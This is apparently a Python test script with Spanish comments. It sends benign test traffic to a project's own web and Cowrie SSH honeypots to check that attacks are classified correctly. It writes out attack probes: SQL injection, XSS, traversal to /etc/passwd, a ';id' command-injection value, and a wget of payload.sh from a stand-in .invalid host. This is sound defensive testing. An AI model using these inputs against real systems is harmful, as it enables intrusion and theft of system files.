#!/usr/bin/env python3
"""Genera tráfico benigno y controlado contra los honeypots de Winee de Pou.

Por defecto solo prueba el señuelo web. Añade --ssh para probar Cowrie si
sshpass y ssh están instalados y conoces una credencial de Cowrie de userdb.txt.
No ejecuta explotación real, no descarga payloads y no escanea rangos/IPs.
"""
from __future__ import annotations

import argparse
import shutil
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from dataclasses import dataclass


@dataclass
class Test:
    name: str
    expected: str
    method: str
    path: str
    data: dict[str, str] | None = None
    user_agent: str = "Winee-De-Pou-Test/1.0"


def send_http(base: str, test: Test, timeout: float) -> tuple[bool, str]:
    url = base.rstrip("/") + test.path
    payload = None
    headers = {"User-Agent": test.user_agent}
    if test.data is not None:
        payload = urllib.parse.urlencode(test.data).encode()
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    req = urllib.request.Request(url, data=payload, headers=headers, method=test.method)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as response:
            return True, f"HTTP {response.status}"
    except urllib.error.HTTPError as exc:
        # Un 4xx/5xx también confirma que el servicio recibió y respondió.
        return True, f"HTTP {exc.code}"
    except (urllib.error.URLError, TimeoutError, OSError) as exc:
        return False, str(exc)


def run_ssh(host: str, port: int, username: str, password: str, timeout: int) -> list[tuple[str, bool, str]]:
    sshpass = shutil.which("sshpass")
    ssh = shutil.which("ssh")
    if not sshpass or not ssh:
        return [("Cowrie SSH", False, "requiere los comandos ssh y sshpass")]

    common = [ssh, "-p", str(port), "-o", "StrictHostKeyChecking=no",
              "-o", "UserKnownHostsFile=/dev/null", "-o", "LogLevel=ERROR",
              "-o", f"ConnectTimeout={timeout}", "-o", "PreferredAuthentications=password",
              "-o", "PubkeyAuthentication=no"]
    env = {**__import__("os").environ, "SSHPASS": password}
    results: list[tuple[str, bool, str]] = []

    # Credencial deliberadamente incorrecta para generar auth_attempt.
    bad = subprocess.run([sshpass, "-e", *common, f"{username}@{host}", "exit"],
                         env={**env, "SSHPASS": "clave-incorrecta-winee-test"},
                         capture_output=True, text=True, timeout=timeout + 5)
    results.append(("Cowrie: intento de login fallido (brute_force)", True,
                    "intento enviado; revisa cowrie.login.failed"))

    # Cowrie usa una shell emulada. Estos comandos se registran, no se ejecutan
    # en el sistema anfitrión. La URL .invalid no puede resolver en DNS.
    commands = "uname -a\nwget http://winee-test.invalid/payload.sh\nexit\n"
    try:
        proc = subprocess.run([sshpass, "-e", *common, "-tt", f"{username}@{host}"],
                              input=commands, env=env, capture_output=True, text=True,
                              timeout=timeout + 20)
        results.append(("Cowrie: comandos (post_exploitation / malware_download)",
                        proc.returncode == 0,
                        "sesión enviada" if proc.returncode == 0 else
                        (proc.stderr.strip()[-240:] or f"ssh terminó con código {proc.returncode}")))
    except subprocess.TimeoutExpired:
        results.append(("Cowrie: comandos", False, "timeout esperando a Cowrie"))
    return results


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--web", default="http://127.0.0.1:8080", help="URL base del honeypot web")
    ap.add_argument("--timeout", type=float, default=5.0)
    ap.add_argument("--delay", type=float, default=0.6, help="pausa entre peticiones para no disparar el rate limit")
    ap.add_argument("--ssh", action="store_true", help="incluye pruebas SSH contra Cowrie")
    ap.add_argument("--ssh-host", default="127.0.0.1")
    ap.add_argument("--ssh-port", type=int, default=2222)
    ap.add_argument("--ssh-user", default="root", help="usuario definido en cowrie/userdb.txt")
    ap.add_argument("--ssh-password", default="root", help="contraseña definida en cowrie/userdb.txt")
    args = ap.parse_args()

    tests = [
        Test("Reconocimiento de ruta sensible", "recon_scan", "GET", "/.env", user_agent="Winee-De-Pou-Test/1.0"),
        Test("SQL injection", "sqli", "GET", "/search?" + urllib.parse.urlencode({"q": "' OR 1=1 --"})),
        Test("Cross-site scripting", "xss", "GET", "/comment?" + urllib.parse.urlencode({"comment": "<script>alert(1)</script>"})),
        Test("Path traversal / LFI", "lfi_rfi", "GET", "/view?" + urllib.parse.urlencode({"file": "../../etc/passwd"})),
        Test("Command injection simulada", "command_injection", "GET", "/ping?" + urllib.parse.urlencode({"host": "127.0.0.1;id"})),
        Test("Intento de login web", "brute_force", "POST", "/login", {"username": "winee_test", "password": "clave-incorrecta"}),
    ]

    print(f"Destino web: {args.web}")
    print("Se enviarán patrones de prueba inocuos; no se ejecutarán comandos ni payloads reales.\n")
    ok = 0
    for test in tests:
        success, detail = send_http(args.web, test, args.timeout)
        if success:
            ok += 1
        status = "ENVIADO" if success else "ERROR"
        print(f"[{status}] {test.name:34} esperado={test.expected:20} {detail}")
        time.sleep(max(0.0, args.delay))

    if args.ssh:
        print("\nPruebas SSH contra Cowrie:")
        try:
            ssh_results = run_ssh(args.ssh_host, args.ssh_port, args.ssh_user, args.ssh_password,
                                  int(args.timeout))
            for name, success, detail in ssh_results:
                print(f"[{'ENVIADO' if success else 'ERROR'}] {name}: {detail}")
                ok += int(success)
        except (subprocess.TimeoutExpired, OSError) as exc:
            print(f"[ERROR] Cowrie SSH: {exc}")

    print("\nTráfico enviado. Esto NO demuestra todavía que Vector/OpenSearch lo hayan clasificado.")
    print("Espera unos segundos y exporta los eventos para comprobar attack_type:")
    print("  cd modules/pipeline")
    print("  python3 tools/export_events.py --format csv --since 15m --out ../../winee-test-events.csv")
    print("Compara la columna attack_type con las categorías 'esperado' impresas arriba.")
    print(f"\nPeticiones web respondidas: {ok}/{len(tests)}")
    return 0 if ok == len(tests) else 1


if __name__ == "__main__":
    raise SystemExit(main())
